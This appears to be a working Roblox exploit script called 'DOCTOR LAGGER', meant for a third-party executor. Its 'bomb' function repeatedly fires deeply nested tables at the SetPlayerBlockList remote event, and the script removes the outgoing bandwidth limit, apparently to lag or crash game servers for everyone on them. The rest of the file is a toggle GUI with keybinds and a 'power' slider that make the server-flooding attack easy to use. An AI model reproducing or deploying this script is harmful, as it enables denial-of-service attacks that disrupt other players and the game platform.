--// SERVICES
local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local player = Players.LocalPlayer
local lowEndPower = 265 
local ConfigFile = "LaggerConfig.json"

local keybinds = { Main = Enum.KeyCode.V, LowEnd = Enum.KeyCode.B }
local laggerStates = { Main = false, LowEnd = false }
local lagThreads = { Main = nil, LowEnd = nil }
local statusLabels, switchBalls, keybindButtons = {}, {}, {}
local listeningFor = nil

-- Save configuration to file
local function SaveConfig()
    local data = {
        LowEndPower = lowEndPower,
        MainKey = keybinds.Main.Name,
        LowEndKey = keybinds.LowEnd.Name
    }
    local success, err = pcall(function()
        writefile(ConfigFile, HttpService:JSONEncode(data))
    end)
    if not success then
        warn("Failed to save config: ", err)
    end
end

-- Load configuration from file
local function LoadConfig()
    local fileExists = pcall(function()
        return isfile(ConfigFile)
    end)
    
    if fileExists and isfile(ConfigFile) then
        local success, fileData = pcall(function()
            return readfile(ConfigFile)
        end)
        
        if success and fileData and fileData ~= "" then
            local decodedSuccess, data = pcall(function() 
                return HttpService:JSONDecode(fileData) 
            end)
            if decodedSuccess and data then
                lowEndPower = data.LowEndPower or 265
                if data.MainKey then
                    keybinds.Main = Enum.KeyCode[data.MainKey] or Enum.KeyCode.V
                end
                if data.LowEndKey then
                    keybinds.LowEnd = Enum.KeyCode[data.LowEndKey] or Enum.KeyCode.B
                end
            end
        end
    end
end

LoadConfig()

--// LAG ENGINE
local function bomb(amt)
    local main, spam = {}, {{}}
    local z = spam[1]
    
    for i = 1, amt do 
        local t = {} 
        table.insert(z, t) 
        z = t 
    end
    
    local max = math.min(499999/(amt+2), 1500)
    for i = 1, max do 
        table.insert(main, spam) 
    end
    
    pcall(function() 
        game:GetService("RobloxReplicatedStorage").SetPlayerBlockList:FireServer(main) 
    end)
end

local function toggleLagger(lType)
    laggerStates[lType] = not laggerStates[lType]
    local active = laggerStates[lType]
    
    -- UI Status Update (Preto/Branco)
    statusLabels[lType].Text = (lType == "Main" and "Main" or "LowEnd") .. (active and ": ON" or ": OFF")
    statusLabels[lType].TextColor3 = active and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(100, 100, 100)
    
    -- Animate switch (Cores de Toggle Dark)
    TweenService:Create(switchBalls[lType], TweenInfo.new(0.2), {
        Position = active and UDim2.new(1, -16, 0.5, -7) or UDim2.new(0, 2, 0.5, -7),
        BackgroundColor3 = active and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(50, 50, 50)
    }):Play()
    
    if active then
        lagThreads[lType] = task.spawn(function()
            while laggerStates[lType] do
                pcall(function() 
                    game:GetService("NetworkClient"):SetOutgoingKBPSLimit(lType == "Main" and math.huge or 25000) 
                end)
                bomb(lType == "Main" and 270 or lowEndPower)
                task.wait(lType == "Main" and 0.3 or 0.8)
            end
        end)
    elseif lagThreads[lType] then 
        task.cancel(lagThreads[lType]) 
        lagThreads[lType] = nil 
    end
end

--// UI CONSTRUCTION
local screenGui = Instance.new("ScreenGui", CoreGui)
local mainFrame = Instance.new("Frame", screenGui)

-- Main window (Fundo Preto)
mainFrame.Size = UDim2.new(0, 300, 0, 210)
mainFrame.Position = UDim2.new(0.5, -150, 0.5, -105)
mainFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0) -- Preto Puro
mainFrame.BorderSizePixel = 0
Instance.new("UICorner", mainFrame).CornerRadius = UDim.new(0, 8)
local stroke = Instance.new("UIStroke", mainFrame)
stroke.Color = Color3.fromRGB(40, 40, 40) -- Borda Cinza Escura
stroke.Thickness = 1.5

-- Title bar
local titleBar = Instance.new("Frame", mainFrame)
titleBar.Size = UDim2.new(1, 0, 0, 40)
titleBar.BackgroundTransparency = 1

local titleLabel = Instance.new("TextLabel", titleBar)
titleLabel.Size = UDim2.new(1, -50, 1, 0)
titleLabel.Position = UDim2.new(0, 12, 0, 0)
titleLabel.BackgroundTransparency = 1
titleLabel.Text = "DOCTOR LAGGER"
titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
titleLabel.Font = Enum.Font.GothamBold
titleLabel.TextSize = 11
titleLabel.TextXAlignment = 0

-- Close button
local close = Instance.new("TextButton", mainFrame)
close.Size = UDim2.new(0, 25, 0, 25)
close.Position = UDim2.new(1, -30, 0, 7)
close.BackgroundTransparency = 1
close.Text = "×"
close.TextColor3 = Color3.fromRGB(255, 255, 255)
close.TextSize = 24
close.MouseButton1Click:Connect(function() screenGui:Destroy() end)

local yPositions = {Main = 45, LowEnd = 100}

for mode, yPos in pairs(yPositions) do
    local isLowEnd = (mode == "LowEnd")
    local container = Instance.new("Frame", mainFrame)
    
    container.Size = UDim2.new(0, 276, 0, isLowEnd and 85 or 45)
    container.Position = UDim2.new(0.5, -138, 0, yPos)
    container.BackgroundColor3 = Color3.fromRGB(15, 15, 15) -- Cinza Quase Preto
    Instance.new("UICorner", container).CornerRadius = UDim.new(0, 6)
    
    -- Keybind button
    local keybindBtn = Instance.new("TextButton", container)
    keybindBtn.Size = UDim2.new(0, 65, 0, 30)
    keybindBtn.Position = UDim2.new(0, 6, 0, 7)
    keybindBtn.BackgroundColor3 = Color3.fromRGB(30, 30, 30) -- Botão Cinza
    keybindBtn.Text = keybinds[mode].Name
    keybindBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    keybindBtn.Font = Enum.Font.GothamBold
    keybindBtn.TextSize = 12
    Instance.new("UICorner", keybindBtn).CornerRadius = UDim.new(0, 4)
    keybindButtons[mode] = keybindBtn
    
    -- Status label
    local statusLabel = Instance.new("TextLabel", container)
    statusLabel.Size = UDim2.new(0.5, 0, 0, 30)
    statusLabel.Position = UDim2.new(0, 80, 0, 7)
    statusLabel.BackgroundTransparency = 1
    statusLabel.Text = (isLowEnd and "LowEnd" or "Main") .. ": OFF"
    statusLabel.TextColor3 = Color3.fromRGB(150, 150, 150)
    statusLabel.Font = Enum.Font.GothamBold
    statusLabel.TextSize = 12
    statusLabel.TextXAlignment = 0
    statusLabels[mode] = statusLabel
    
    -- Toggle switch
    local switch = Instance.new("TextButton", container)
    switch.Size = UDim2.new(0, 38, 0, 20)
    switch.Position = UDim2.new(1, -45, 0, 12)
    switch.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
    switch.Text = ""
    Instance.new("UICorner", switch).CornerRadius = UDim.new(1, 0)
    
    local switchBall = Instance.new("Frame", switch)
    switchBall.Size = UDim2.new(0, 14, 0, 14)
    switchBall.Position = UDim2.new(0, 2, 0.5, -7)
    switchBall.BackgroundColor3 = Color3.fromRGB(60, 60, 60)
    Instance.new("UICorner", switchBall).CornerRadius = UDim.new(1, 0)
    switchBalls[mode] = switchBall
    
    switch.MouseButton1Click:Connect(function() toggleLagger(mode) end)
    keybindBtn.MouseButton1Click:Connect(function() 
        listeningFor = mode 
        keybindBtn.Text = "..." 
    end)
    
    if isLowEnd then
        local powerLabel = Instance.new("TextLabel", container)
        powerLabel.Size = UDim2.new(1, -20, 0, 18)
        powerLabel.Position = UDim2.new(0, 10, 0, 42)
        powerLabel.BackgroundTransparency = 1
        powerLabel.Text = "POWER: " .. lowEndPower
        powerLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
        powerLabel.Font = Enum.Font.GothamBold
        powerLabel.TextSize = 10
        
        local sliderBg = Instance.new("Frame", container)
        sliderBg.Size = UDim2.new(1, -30, 0, 4)
        sliderBg.Position = UDim2.new(0, 15, 0, 68)
        sliderBg.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
        
        local sliderFill = Instance.new("Frame", sliderBg)
        sliderFill.Size = UDim2.new((lowEndPower-1)/289, 0, 1, 0)
        sliderFill.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        
        local sliderKnob = Instance.new("Frame", sliderFill)
        sliderKnob.AnchorPoint = Vector2.new(0.5, 0.5)
        sliderKnob.Position = UDim2.new(1, 0, 0.5, 0)
        sliderKnob.Size = UDim2.new(0, 12, 0, 12)
        sliderKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        Instance.new("UICorner", sliderKnob).CornerRadius = UDim.new(1, 0)
        
        local dragging = false
        local function updateSlider(input)
            local ratio = math.clamp((input.Position.X - sliderBg.AbsolutePosition.X) / sliderBg.AbsoluteSize.X, 0, 1)
            lowEndPower = math.floor(ratio * 289 + 1)
            sliderFill.Size = UDim2.new(ratio, 0, 1, 0)
            powerLabel.Text = "POWER: " .. lowEndPower
        end
        
        sliderBg.InputBegan:Connect(function(input) 
            if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then 
                dragging = true 
                updateSlider(input) 
            end 
        end)
        
        UserInputService.InputChanged:Connect(function(input) 
            if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then 
                updateSlider(input) 
            end 
        end)
        
        UserInputService.InputEnded:Connect(function(input) 
            if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then 
                dragging = false 
                SaveConfig() 
            end 
        end)
    end
end

--// DRAG LOGIC
local isDragging = false
local dragStart = nil
local startPosition = nil

titleBar.InputBegan:Connect(function(input) 
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then 
        isDragging = true 
        dragStart = input.Position 
        startPosition = mainFrame.Position 
    end 
end)

UserInputService.InputChanged:Connect(function(input) 
    if isDragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
        local delta = input.Position - dragStart 
        mainFrame.Position = UDim2.new(startPosition.X.Scale, startPosition.X.Offset + delta.X, startPosition.Y.Scale, startPosition.Y.Offset + delta.Y)
    end 
end)

titleBar.InputEnded:Connect(function(input) 
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then 
        isDragging = false 
    end 
end)

--// INPUT HANDLING
UserInputService.InputBegan:Connect(function(input, processed)
    if processed then return end
    
    if listeningFor then
        if input.KeyCode then
            keybinds[listeningFor] = input.KeyCode
            keybindButtons[listeningFor].Text = input.KeyCode.Name
            listeningFor = nil
            SaveConfig()
        end
    elseif input.KeyCode == keybinds.Main then 
        toggleLagger("Main")
    elseif input.KeyCode == keybinds.LowEnd then 
        toggleLagger("LowEnd")
    elseif input.KeyCode == Enum.KeyCode.LeftControl then 
        mainFrame.Visible = not mainFrame.Visible 
    end
end)
